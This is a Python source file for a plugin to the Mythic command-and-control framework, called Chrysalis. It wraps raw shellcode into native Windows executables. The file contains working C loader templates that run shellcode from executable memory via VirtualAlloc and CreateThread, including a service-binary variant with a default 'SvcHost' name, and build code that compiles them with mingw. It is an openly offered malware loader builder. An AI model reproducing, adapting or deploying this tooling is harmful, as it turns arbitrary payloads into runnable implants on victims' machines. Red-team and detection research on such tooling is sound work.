import asyncio
import os
import pathlib
import shutil
import subprocess
import tempfile
from mythic_container.PayloadBuilder import *
from mythic_container.MythicCommandBase import *
from mythic_container.MythicRPC import *


_SIMPLE_EXE_TMPL = """\
#include <windows.h>
static const unsigned char _sc[] = {{{bytes}}};
int WINAPI WinMain(HINSTANCE h,HINSTANCE p,LPSTR c,int s){{
    (void)h;(void)p;(void)c;(void)s;
    PVOID m=VirtualAlloc(NULL,sizeof(_sc),MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE);
    if(!m)return 1;
    for(DWORD i=0;i<sizeof(_sc);i++)((BYTE*)m)[i]=_sc[i];
    HANDLE t=CreateThread(NULL,0,(LPTHREAD_START_ROUTINE)m,NULL,0,NULL);
    if(!t)return 2;
    WaitForSingleObject(t,INFINITE);
    return 0;
}}
"""

# Service EXE: signals SERVICE_RUNNING immediately so SCM does not time out,
# then executes shellcode on a background thread.
_SERVICE_EXE_TMPL = """\
#include <windows.h>
static const unsigned char _sc[] = {{{bytes}}};
static SERVICE_STATUS        _ss;
static SERVICE_STATUS_HANDLE _ssh;
static VOID WINAPI _ctrl(DWORD c){{(void)c;}}
static DWORD WINAPI _runner(LPVOID p){{
    (void)p;
    PVOID m=VirtualAlloc(NULL,sizeof(_sc),MEM_COMMIT|MEM_RESERVE,PAGE_EXECUTE_READWRITE);
    if(!m)return 1;
    for(DWORD i=0;i<sizeof(_sc);i++)((BYTE*)m)[i]=_sc[i];
    HANDLE t=CreateThread(NULL,0,(LPTHREAD_START_ROUTINE)m,NULL,0,NULL);
    if(t)WaitForSingleObject(t,INFINITE);
    return 0;
}}
static VOID WINAPI _svcmain(DWORD argc,LPSTR*argv){{
    (void)argc;(void)argv;
    _ssh=RegisterServiceCtrlHandlerA("{svc_name}",_ctrl);
    if(!_ssh)return;
    _ss.dwServiceType=SERVICE_WIN32_OWN_PROCESS;
    _ss.dwCurrentState=SERVICE_RUNNING;
    _ss.dwControlsAccepted=SERVICE_ACCEPT_STOP;
    SetServiceStatus(_ssh,&_ss);
    CreateThread(NULL,0,_runner,NULL,0,NULL);
}}
int main(void){{
    SERVICE_TABLE_ENTRYA t[]={{{{"{svc_name}",_svcmain}},{{NULL,NULL}}}};
    StartServiceCtrlDispatcherA(t);
    return 0;
}}
"""


class _RequiresShellcode:
    """Accept any payload whose build_metadata declares format=shellcode.

    Emits only the keys present in PayloadBuildMetadata (architecture +
    format), so the Mythic Go validator's @> check passes for any agent that
    sets PayloadBuildMetadataFormat.Shellcode — regardless of agent type or OS.
    Omitting os avoids a mismatch since build_metadata does not carry that key.
    """
    def to_json(self) -> dict:
        return {"format": "shellcode"}


class Chrysalis(PayloadType):
    name = "chrysalis"
    file_extension = "exe"
    author = "@vananti"
    supported_os = [SupportedOS.Windows]
    wrapper = True
    wrapped_payloads = []
    wrapper_payload_requirements = [
        WrapperPayloadRequirement(requires=_RequiresShellcode()),
    ]
    note = (
        "Wraps any raw shellcode payload into a native Windows EXE. "
        "simple_exe: windowless WinMain loader (VirtualAlloc+CreateThread). "
        "service_exe: Windows service binary — registers with SCM, signals "
        "SERVICE_RUNNING immediately, runs shellcode on a background thread."
    )
    supports_dynamic_loading = False
    mythic_encrypts = False
    c2_profiles = []

    agent_path      = pathlib.Path(".") / "chrysalis"
    agent_icon_path = agent_path / "mythic" / "agent_functions" / "chrysalis.svg"
    agent_code_path = agent_path / "agent_code"

    build_parameters = [
        BuildParameter(
            name="loader_type",
            parameter_type=BuildParameterType.ChooseOne,
            description=(
                "simple_exe: windowless WinMain, VirtualAlloc+CreateThread. "
                "service_exe: Windows service binary via StartServiceCtrlDispatcher."
            ),
            choices=["simple_exe", "service_exe"],
            default_value="simple_exe",
            required=False,
        ),
        BuildParameter(
            name="service_name",
            parameter_type=BuildParameterType.String,
            description="Service name for RegisterServiceCtrlHandler / StartServiceCtrlDispatcher (service_exe only).",
            default_value="SvcHost",
            required=False,
        ),
    ]

    build_steps = [
        BuildStep(step_name="Checking",   step_description="Verifying wrapped payload is raw shellcode"),
        BuildStep(step_name="Generating", step_description="Generating C loader source"),
        BuildStep(step_name="Compiling",  step_description="Compiling native EXE with mingw-w64"),
    ]

    async def build(self) -> BuildResponse:
        resp = BuildResponse(status=BuildStatus.Error)
        loop = asyncio.get_event_loop()

        sc_bytes = self.wrapped_payload
        if not sc_bytes:
            resp.build_message = "Wrapped payload is empty"
            return resp

        if sc_bytes[:2] == b"\x4d\x5a":
            await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid, StepName="Checking",
                StepStdout="Wrapped payload has MZ header — must be raw shellcode, not a PE",
                StepSuccess=False,
            ))
            resp.build_message = "Wrapped payload is a PE; select a payload with format=shellcode"
            return resp

        await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
            PayloadUUID=self.uuid, StepName="Checking",
            StepStdout=f"Raw shellcode confirmed ({len(sc_bytes):,} bytes)",
            StepSuccess=True,
        ))

        loader_type  = str(self.get_parameter("loader_type") or "simple_exe")
        service_name = str(self.get_parameter("service_name") or "SvcHost").replace('"', '')
        byte_list    = ", ".join(f"0x{b:02x}" for b in sc_bytes)

        if loader_type == "service_exe":
            src_code   = _SERVICE_EXE_TMPL.format(bytes=byte_list, svc_name=service_name)
            link_flags = ["-mconsole"]
        else:
            src_code   = _SIMPLE_EXE_TMPL.format(bytes=byte_list)
            link_flags = ["-mwindows"]

        build_dir = tempfile.mkdtemp(suffix=f"_chrysalis_{self.uuid}")
        try:
            loader_src = os.path.join(build_dir, "loader.c")
            loader_exe = os.path.join(build_dir, f"{self.uuid}.exe")

            with open(loader_src, "w") as f:
                f.write(src_code)

            await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid, StepName="Generating",
                StepStdout=f"loader.c written ({loader_type}, {len(sc_bytes):,} shellcode bytes)",
                StepSuccess=True,
            ))

            compile_result = await loop.run_in_executor(None, lambda: subprocess.run(
                ["x86_64-w64-mingw32-gcc", "-O2", "-s"] + link_flags + ["-o", loader_exe, loader_src],
                capture_output=True, text=True,
            ))

            await SendMythicRPCPayloadUpdatebuildStep(MythicRPCPayloadUpdateBuildStepMessage(
                PayloadUUID=self.uuid, StepName="Compiling",
                StepStdout=(compile_result.stdout or "") + (compile_result.stderr or ""),
                StepSuccess=compile_result.returncode == 0,
            ))

            if compile_result.returncode != 0 or not os.path.isfile(loader_exe):
                resp.build_stderr  = compile_result.stderr
                resp.build_message = f"{loader_type}: compile failed"
                return resp

            with open(loader_exe, "rb") as f:
                resp.payload = f.read()

            resp.status        = BuildStatus.Success
            resp.build_message = (
                f"{loader_type} build successful ({len(resp.payload):,} bytes)"
                + (f" — service name: {service_name}" if loader_type == "service_exe" else "")
                + " — rename downloaded file to .exe"
            )
        finally:
            shutil.rmtree(build_dir, ignore_errors=True)

        return resp
